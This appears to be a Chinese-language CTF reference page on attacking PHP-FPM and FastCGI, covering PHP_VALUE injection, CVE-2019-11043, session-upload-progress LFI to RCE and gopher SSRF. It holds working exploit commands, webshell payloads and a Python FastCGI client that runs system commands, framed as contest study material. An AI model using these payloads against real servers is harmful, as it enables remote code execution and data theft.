---
title: CTF Web - PHP-FPM 与 FastCGI 攻击
categories: ["web"]
topics:
  - FastCGI 协议
  - php-fpm 配置
  - CVE-2019-11043
  - session.upload_progress
  - LFI 转 RCE
  - PHP_VALUE 注入
  - SSRF gopher 打 FPM
signals:
  - "File not found."
  - "FastCGI"
  - "php-fpm"
  - "PHP_VALUE"
  - "session.upload_progress"
  - "9000"
  - "?file="
load_when: 题目是 Nginx + PHP-FPM、出现 LFI/上传/SSRF，或内网有 9000/php-fpm socket 时加载。
---
# PHP-FPM 与 FastCGI 攻击

> **适用版本**: FastCGI 1.0；PHP-FPM 5.3–8.4（重点 7.x/8.x）；nginx 1.x `ngx_http_fastcgi_module`；CVE-2019-11043 影响 PHP < 7.1.33 / 7.2.24 / 7.3.11
> **最后更新**: 2026-11-29
> **覆盖**: FastCGI 记录结构、FPM 配置、PHP_VALUE/auto_prepend_file、CVE-2019-11043、session.upload_progress、LFI2RCE、gopher SSRF
> **参考**: 见文末「参考来源」

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 访问任意 `.php` 返回 **`File not found.`**：说明请求已到达 PHP-FPM，但 `SCRIPT_FILENAME` 指向的文件不存在，这是 FPM 的典型响应。
- nginx 返回 502 Bad Gateway，且错误日志/响应头提示 `connect() failed ... php-fpm`。
- URL 支持 `/index.php/foo/bar` 这类 PATH_INFO，或页面出现 `?file=`、`include`、`download.php`、`view.php`。
- SSRF 点可访问内网 `127.0.0.1:9000`，或端口扫描发现 9000/Unix socket。

### 5 分钟检查清单

```bash
# 1) 指纹：FPM 是否在链路里
curl -i --max-time 5 http://target.example/index.php | head -30
curl -i --max-time 5 http://target.example/nope.php | head -15

# 2) 常见 LFI 形态与 PATH_INFO
curl -s 'http://target.example/index.php?file=/etc/passwd' | head -5
curl -i --max-time 5 http://target.example/index.php/foo/bar | head -15

# 3) 有 cgi-fcgi 时直接问 FPM 状态（pm.status_path 需开启）
SCRIPT_FILENAME=/status SCRIPT_NAME=/status REQUEST_METHOD=GET cgi-fcgi -bind -connect 127.0.0.1:9000
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| `.php` 返回 `File not found.` | 请求进 FPM，`SCRIPT_FILENAME` 不存在；可能可用 PATH_INFO 或已知脚本路径打 FastCGI |
| 502 且 nginx 日志连不上 9000/socket | FPM 未启动或监听地址不同；先确认 socket 路径/端口 |
| `/index.php/foo` 正常、`/foo.php` 也正常 | nginx 配了 `fastcgi_split_path_info`，PATH_INFO 可控，CVE-2019-11043 值得一试 |
| 任意页面 POST 后出现 `sess_*` | session.upload_progress 可用，配合 LFI 可 RCE |

## 核心知识点

### 1. FastCGI 记录结构

FastCGI 是二进制协议，每记录以 8 字节头开始：`version`（`FCGI_VERSION_1=1`）、`type`、`requestId`（大端 16 位，管理记录为 0）、`contentLength`（大端 16 位）、`paddingLength`、`reserved`。

类型：`BEGIN_REQUEST=1`、`ABORT=2`、`END_REQUEST=3`、`PARAMS=4`、`STDIN=5`、`STDOUT=6`、`STDERR=7`、`DATA=8`、`GET_VALUES=9`、`GET_VALUES_RESULT=10`、`UNKNOWN_TYPE=11`。`BEGIN_REQUEST` body 为 `roleB1, roleB0, flags, reserved[5]`，role `RESPONDER=1`、`AUTHORIZER=2`、`FILTER=3`；`flags` 的 `FCGI_KEEP_CONN=1` 表示复用连接。`PARAMS` body 是 name-value 对：长度字段首字节高位 0 表示 1 字节长度，1 表示后续 4 字节大端长度。请求以空 `PARAMS`、空 `STDIN` 记录结束；应用以 STDOUT/STDERR 回包，最后 `END_REQUEST` 带 appStatus 与 protocolStatus（0 COMPLETE、1 CANT_MPX_CONN、2 OVERLOADED、3 UNKNOWN_ROLE）。

### 2. FPM pool、监听与关键配置

```ini
[www]
listen = /run/php/php8.1-fpm.sock   ; 或 127.0.0.1:9000
user = www-data
security.limit_extensions = .php .php3 .php4 .php5 .php7   ; 置空 = 任意后缀交给 PHP
catch_workers_output = yes
```

`php.ini` 侧重点：`cgi.fix_pathinfo=1`（默认 1，决定 PATH_INFO 与脚本文件解析）、`session.save_path`、`session.upload_progress.*`、`allow_url_include`（默认 Off）。nginx 侧典型配置：

```nginx
location ~ \.php$ {
    fastcgi_pass unix:/run/php/php8.1-fpm.sock;
    fastcgi_split_path_info ^(.+?\.php)(/.*)$;
    include fastcgi_params;  # SCRIPT_FILENAME=$document_root$fastcgi_script_name; PATH_INFO=$fastcgi_path_info
}
```

`SCRIPT_FILENAME` 必须是 FPM 可见的绝对路径；仅给 `DOCUMENT_ROOT` 不会执行。`pm.status_path` 默认关闭，开了才能用 `/status`；`ping.path` 同理。

### 3. PHP_VALUE / PHP_ADMIN_VALUE / auto_prepend_file

FPM 支持把 `PHP_VALUE` 和 `PHP_ADMIN_VALUE` 作为 FastCGI 参数传入，效果等价于在请求级修改 php.ini。`PHP_VALUE` 用于 `PHP_INI_USER/PERDIR` 项，`PHP_ADMIN_VALUE` 可改 `PHP_INI_SYSTEM` 项。值用换行分隔，如 `PHP_VALUE=$'auto_prepend_file=php://input\nallow_url_include=1'`。

`auto_prepend_file` 会在目标脚本执行前加载指定文件；`php://input` 直接把 POST body 当 PHP 代码（推荐，不受 base64/URL 长度限制），`data://` 则需 `allow_url_include=1`。

随后向任意已存在的 `.php` 发 POST，body 为 `<?php system($_GET[1]); ?>`。前提是能控制 FastCGI 参数（直接连 FPM、SSRF、或 nginx 配置把可控值塞进 `fastcgi_param`）。`PHP_ADMIN_VALUE` 还可覆盖 `disable_functions`、`open_basedir` 等，但不同版本对可改项有限制，**以目标 phpinfo 为准**。

### 4. CVE-2019-11043

影响 PHP-FPM + nginx 且 nginx 使用 `fastcgi_split_path_info` 并把 `PATH_INFO` 传给 FPM 的配置。FPM 在处理空 `PATH_INFO`/特殊路径时对 `env_path_info` 计算下溢，攻击者可通过精心构造的 URL 让 query string 中的 `PHP_VALUE` 被当作 FPM 配置，从而设置 `auto_prepend_file=php://input` 执行代码。修复版本为 7.1.33、7.2.24、7.3.11。该漏洞对 nginx 配置高度敏感，不是所有 Nginx+FPM 都中；**未实际打通前只算「疑似」**。工具用 `phuip-fpizdam http://target.example/index.php`，成功后按其输出的参数名构造请求。

### 5. session.upload_progress + LFI

当 `session.upload_progress.enabled=On`（默认 On）时，PHP 会把上传进度写入 session 文件。攻击者上传文件，同时把表单字段名设为 `PHP_SESSION_UPLOAD_PROGRESS`，字段值（含 `<?php ... ?>`）写入 session。

FPM 写入 `/tmp/sess_<PHPSESSID>`（或 `session.save_path` 指定目录），内容形如 `upload_progress_<value>|a:...`。攻击者用自己指定的 `PHPSESSID`（`session.use_strict_mode=0` 时可用任意值），再通过 LFI **include** 该文件，文件里的 `<?php ... ?>` 被执行。

约束：需要 LFI 是 include 而非纯读取（`file_get_contents` 不执行）；`session.upload_progress.cleanup=On`（默认）会在请求结束时删除文件，必须用大文件/慢速上传把请求拖在写入状态，或并发抢在删除前 include；`session.save_path` 需已知（`/tmp`、`/var/lib/php/sessions` 常见）。`session.use_strict_mode=1` 会拒绝未初始化的 SID，需先正常获取一个会话。

### 6. SSRF → FastCGI（gopher）

若能从 SSRF 控制原始 TCP 字节，可直接对 `127.0.0.1:9000` 发 FastCGI 记录。必须是完整记录流：`BEGIN_REQUEST(role=RESPONDER)` → `PARAMS`（含 `SCRIPT_FILENAME`、`PHP_VALUE`、`REQUEST_METHOD`）→ 空 `PARAMS` → `STDIN`（PHP 代码）→ 空 `STDIN`。只发 HTTP 请求或 base64 字符串不会成功。gopher URL 需逐字节百分号编码：

```text
gopher://127.0.0.1:9000/_%01%01%00%01%00%08%00%00%00%00%00%00%00%00%00...
```

用 `auto_prepend_file=php://input` 时，STDIN 就是 PHP 代码；用 `data://` 时把 base64 放进 `PHP_VALUE`，STDIN 可为空。gopher 只能打 TCP，Unix socket 需要别的原语；URL 长度受客户端/服务端限制，长 payload 优先 `php://input` 缩短参数。

## 攻击链与解题流程

### Step 1：确认 FPM 与可达路径

```bash
curl -s -i http://target.example/index.php/anything | head
```

若返回 `File not found.`，记下已知存在的脚本路径（`/index.php`、`/upload.php`），后面 `SCRIPT_FILENAME` 用它。失败分支：全站 404 且无 `.php`，可能不是 FPM 架构。

### Step 2：寻找入口原语

按优先级收集：LFI（`?file=`）、上传点、SSRF、直接暴露的 9000、nginx 配置泄漏。LFI 先确认能否 include：

```bash
curl -s 'http://target.example/index.php?file=/etc/passwd'
curl -s 'http://target.example/index.php?file=php://filter/convert.base64-encode/resource=index.php'
```

失败分支：`/etc/passwd` 能读但 PHP 不执行，说明只是读文件；需要日志/session/上传写入可执行内容。

### Step 3A：session.upload_progress（无需 CVE）

```bash
# 大文件拖住上传，同时并发 include 会话文件
dd if=/dev/zero of=/tmp/big.bin bs=1M count=50
curl -s -b 'PHPSESSID=abcdef123456' -c /tmp/cj \
  -F 'PHP_SESSION_UPLOAD_PROGRESS=<?php system($_GET["cmd"]); ?>' \
  -F 'f=@/tmp/big.bin' http://target.example/upload.php &
for i in $(seq 1 50); do curl -s "http://target.example/index.php?file=/tmp/sess_abcdef123456&cmd=id"; done
```

成功标志：响应里出现 `uid=...`。失败分支：文件不存在 → 改 `session.save_path`（试 `/var/lib/php/sessions/sess_...`）；文件被清理 → 增大文件/降低上传速度；SID 被拒 → 先访问首页拿合法 SID。

### Step 3B：直接 FastCGI / PHP_VALUE

```bash
env -i SCRIPT_FILENAME=/var/www/html/index.php SCRIPT_NAME=/index.php \
  REQUEST_METHOD=POST \
  PHP_VALUE='auto_prepend_file=php://input
allow_url_include=1' \
  cgi-fcgi -bind -connect 127.0.0.1:9000 <<'PHP'
<?php system('id'); ?>
PHP
```

前提是能连到 FPM。失败分支：`cgi-fcgi` 不存在 → 用 Python 客户端（见工具节）；连接被拒 → 端口/socket 不对；返回空 → 检查 `SCRIPT_FILENAME` 是否存在、记录是否带空 PARAMS/STDIN。

### Step 3C：CVE-2019-11043

```bash
phuip-fpizdam http://target.example/index.php
```

工具探测成功后按其输出构造请求（通常是 `?a=` 之类参数 + POST body）。失败分支：目标 PHP 已修复、nginx 未传 `PATH_INFO`、或 WAF 拦截异常 URL；转 Step 3A/3B。

### Step 3D：SSRF 发 FastCGI

把工具节的 FastCGI 字节流编码成 `gopher://127.0.0.1:9000/_...`，交给 SSRF 点（curl 型 SSRF 可直接请求）。失败分支：SSRF 只允许 http(s) → 找重定向到 gopher、或换用能发原始 TCP 的 SSRF；URL 被截断 → 用 `php://input` 缩短参数。

### Step 4：执行与取 flag

拿到命令执行后，先确认用户与目录（`id`、`pwd`、`ls /`），再读 `/flag`、环境变量、`/proc/self/environ`。若 `disable_functions` 拦了 `system`，用 `PHP_ADMIN_VALUE` 覆盖或改用 `file_get_contents`/`scandir`；`open_basedir` 限制则用 `glob()`/`ini_set` 或换脚本路径。

## 常见变体与绕过

- **`security.limit_extensions` 为空**：上传的 `.jpg`/无后缀文件也会被 FPM 当 PHP 执行；先看 phpinfo 或上传测试。
- **`cgi.fix_pathinfo=1` 的路径回退**：`/upload.jpg/x.php` 在文件不存在时可能回退到已存在的 `upload.jpg` 并执行；需要上传内容含 PHP，且 nginx `try_files`/`fastcgi_split_path_info` 配合。
- **`PHP_VALUE` 被过滤**：换 `PHP_ADMIN_VALUE`、把换行编码进参数、或改从 `fastcgi_param` 注入；不同 SAPI（FPM vs mod_php）行为不同。
- **`auto_prepend_file` 的替代源**：`php://input`、`data://`、`php://filter` 链（`convert.iconv` 生成任意内容，无需上传）、session 文件、nginx/apache 日志（log poisoning）。
- **session 清理绕过**：`cleanup=On` 时用大文件/慢速上传/多并发；`save_path` 不在 `/tmp` 时枚举 Debian 默认 `/var/lib/php/sessions`。
- **CVE-2019-11043 变体**：不同 nginx `fastcgi_split_path_info` 正则、`try_files` 顺序会改变可利用性；工具失败不代表绝对不可打，需手工调 PATH_INFO。
- **SSRF 协议限制**：gopher 被禁时试 `dict://`（通常无 FastCGI 支持）、302 跳到 gopher、curl 的 `--unix-socket` 不可远程；Unix socket 只能靠本地文件原语。

## 工具与脚本模板

### Python：FastCGI 最小客户端

```python
import socket, struct
def rec(t, rid, body=b""): return struct.pack(">BBHHBB", 1, t, rid, len(body), 0, 0) + body
def nv(k, v):
    out = b""
    for s in (k, v):
        n = len(s); out += bytes([n]) if n < 128 else bytes([0x80 | (n >> 24), n >> 16 & 255, n >> 8 & 255, n & 255])
    return out + s
params = {b"SCRIPT_FILENAME": b"/var/www/html/index.php", b"SCRIPT_NAME": b"/index.php",
          b"REQUEST_METHOD": b"POST", b"PHP_VALUE": b"auto_prepend_file=php://input\nallow_url_include=1"}
body = b"".join(nv(k, v) for k, v in params.items())
req = rec(1, 1, struct.pack(">HBxxxxx", 1, 0)) + rec(4, 1, body) + rec(4, 1) + rec(5, 1, b"<?php system('id'); ?>") + rec(5, 1)
s = socket.create_connection(("127.0.0.1", 9000), 5); s.sendall(req); print(s.recv(65535).decode(errors="replace"))
```

`rec(1,...)` 是 BEGIN_REQUEST，`rec(4,1)`/`rec(5,1)` 的空 body 记录负责结束 PARAMS/STDIN。gopher 版把 `req` 做 `quote(req, safe="")` 并加前缀 `gopher://127.0.0.1:9000/_`。

## 易错点与验证

| 易错点 | 如何确认假设 |
| --- | --- |
| `SCRIPT_FILENAME` 用相对路径 | FPM 要求绝对路径且文件存在；先用已知 `index.php` |
| 以为 LFI 读文件就能 RCE | 只有 include 才执行；`file_get_contents`/下载不执行 |
| session 文件总被删 | `cleanup=On` 默认；用大文件/慢速上传/并发，或先确认 `save_path` |
| CVE-2019-11043 工具失败就否定 | 该漏洞依赖 nginx 配置；手工调 PATH_INFO/参数再判断 |

## 进阶方向

- `php_filter_chain_generator`：仅靠 LFI + `php://filter` 的 iconv 链生成任意内容，绕过上传/写入限制。
- 检测与加固：`security.limit_extensions`、`open_basedir`、禁用危险函数、限制 `fastcgi_param` 来源。

## 参考来源

- [FastCGI Specification](https://fastcgi-archives.github.io/FastCGI_Specification.html) — 访问于 2026-11-29
- [HackTricks: 9000 Pentesting FastCGI](https://hacktricks.wiki/en/network-services-pentesting/9000-pentesting-fastcgi.html) — 访问于 2026-11-29
- [PHP Manual: FPM configuration](https://www.php.net/manual/en/install.fpm.configuration.php) — 访问于 2026-11-29
- [nginx: ngx_http_fastcgi_module](https://nginx.org/en/docs/http/ngx_http_fastcgi_module.html) — 访问于 2026-11-29
- [neex/phuip-fpizdam](https://github.com/neex/phuip-fpizdam) — 访问于 2026-11-29
- [NVD: CVE-2019-11043](https://nvd.nist.gov/vuln/detail/CVE-2019-11043) — 访问于 2026-11-29
- [phith0n: FastCGI protocol client gist](https://gist.github.com/phith0n/9615e2420f31048f7e30f3937356cf75) — 访问于 2026-11-29
- [PHP advisory GHSA-qc49-hpvq-g2w6](https://github.com/php/php-src/security/advisories/GHSA-qc49-hpvq-g2w6) — 访问于 2026-11-29
- [PHP Manual: Session configuration](https://www.php.net/manual/en/session.configuration.php) — 访问于 2026-11-29
